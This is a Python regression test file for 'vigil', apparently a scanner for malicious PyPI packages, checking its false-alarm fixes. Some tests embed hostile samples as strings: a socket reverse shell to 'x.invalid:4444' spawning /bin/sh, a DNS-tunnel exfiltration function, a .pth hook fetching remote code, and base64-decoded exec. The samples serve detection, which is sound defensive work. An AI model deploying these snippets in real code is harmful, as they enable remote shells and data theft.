"""Regressions for false alarms found on the benchmark's development split."""
from vigil.analysis.static.collector import Collector
from vigil.analysis.static.python_ast import analyze
from vigil.registry.pypi import pick_repo, repo_root


def rules_of(src: str, ctx: str = "runtime") -> set[str]:
    col = Collector()
    analyze("pkg/mod.py", src, ctx, col)
    return {f.rule for f in col.findings}


def test_sponsor_links_are_not_the_repository():
    urls = {"Funding": "https://github.com/sponsors/hynek", "Source Code": "https://github.com/python-attrs/attrs",
            "Documentation": "https://www.attrs.org/"}
    assert pick_repo(urls) == "https://github.com/python-attrs/attrs"
    assert pick_repo({"GitHub Sponsors": "https://github.com/sponsors/Julian"}) is None
    assert repo_root("https://github.com/o/r/issues/12") == "https://github.com/o/r"
    assert repo_root("https://github.com/o/r.git") == "https://github.com/o/r"
    assert pick_repo({"Issues": "https://github.com/o/r/issues"}, "https://example.org") == "https://github.com/o/r"


def test_fd_redirection_is_not_a_reverse_shell():
    capture = "import os, tempfile\nf = tempfile.TemporaryFile()\nos.dup2(f.fileno(), targetfd)\nos.dup2(f.fileno(), 1)\n"
    assert "IMPACT-REVSHELL" not in rules_of(capture)


def test_real_reverse_shell_still_caught():
    shell = ("import socket, os, pty\ns = socket.socket()\ns.connect(('x.invalid', 4444))\n"
             "os.dup2(s.fileno(), 0)\nos.dup2(s.fileno(), 1)\nos.dup2(s.fileno(), 2)\npty.spawn('/bin/sh')\n")
    assert "IMPACT-REVSHELL" in rules_of(shell)


def test_build_meta_picks_source_repo():
    from vigil.registry.pypi import build_meta
    rel = {"info": {"name": "attrs", "version": "26.1.0", "summary": "x", "home_page": None,
                    "project_urls": {"Funding": "https://github.com/sponsors/hynek",
                                     "Source Code": "https://github.com/python-attrs/attrs", "Homepage": "https://www.attrs.org"}},
           "urls": []}
    proj = {"info": rel["info"], "releases": {"26.1.0": []}}
    m = build_meta(proj, rel, "26.1.0")
    assert m.repository == "https://github.com/python-attrs/attrs"
    assert m.homepage == "https://www.attrs.org"


def test_dns_lookup_of_a_parameter_is_normal():
    lib = "import socket\ndef connect(host, port):\n    return socket.getaddrinfo(host, port)\n"
    assert "NET-DNS" not in rules_of(lib, "import")
    tunnel = "import socket\ndef leak(data):\n    socket.gethostbyname(f'{data}.x.invalid')\n"
    assert "NET-DNS" in rules_of(tunnel, "import")


def _wheel(files: dict[str, str]):
    from vigil.registry.archive import VFS
    vfs = VFS()
    for k, v in files.items():
        vfs.files[f"wheel/{k}"] = v.encode()
    vfs.total_size = sum(len(b) for b in vfs.files.values())
    return vfs


def _pth_severity(line: str) -> str:
    from vigil.analysis.static.engine import analyze_package
    res = analyze_package(_wheel({"x.pth": line + "\n", "x_pkg/__init__.py": ""}), "pypi")
    return next(f.severity.value for f in res.findings if f.rule == "HOOK-PTH")


def test_coverage_style_pth_is_low():
    cov = ("import sys; exec('import os\\n\\nif os.getenv(\"COVERAGE_PROCESS_START\"):\\n try:\\n  import coverage\\n"
           "  coverage.process_startup()\\n except Exception:\\n  pass\\n')")
    assert _pth_severity(cov) == "low"


def test_pth_exec_of_network_code_stays_high():
    bad = "import sys; exec('import urllib.request as u; u.urlopen(\"https://x.invalid/p\").read()')"
    assert _pth_severity(bad) in ("high", "critical")


# --- found on the 301-450 held-out benign set (msrest, fastmcp, debugpy) ---

def test_byte_order_mark_file_still_parses():
    src = "\ufefffrom base64 import b64decode\n\ndef ser(t, d):\n    return eval(t)(d)\n\n\ndef de(a):\n    return b64decode(a)\n"
    assert "OBF-EXEC-DECODED" not in rules_of(src, "import")


def test_unparseable_decode_then_exec_still_caught():
    src = "print 'py2'\nimport base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n"
    assert "OBF-EXEC-DECODED" in rules_of(src, "install")


def test_oauth_docs_and_endpoints_are_not_token_theft():
    src = ('"""Discord OAuth provider. Token verifier for Discord OAuth tokens."""\n'
           'TOKEN = "https://discord.com/api/oauth2/token"\nREPOS = "https://api.github.com/user/repos"\n')
    got = rules_of(src)
    assert "COLLECT-BROWSER" not in got and "WORM-PROPAGATE" not in got


def test_vendored_debugger_is_dormant():
    from vigil.analysis.static.engine import DORMANT_RE
    assert DORMANT_RE.search("debugpy/_vendored/pydevd/winappdbg/process.py")
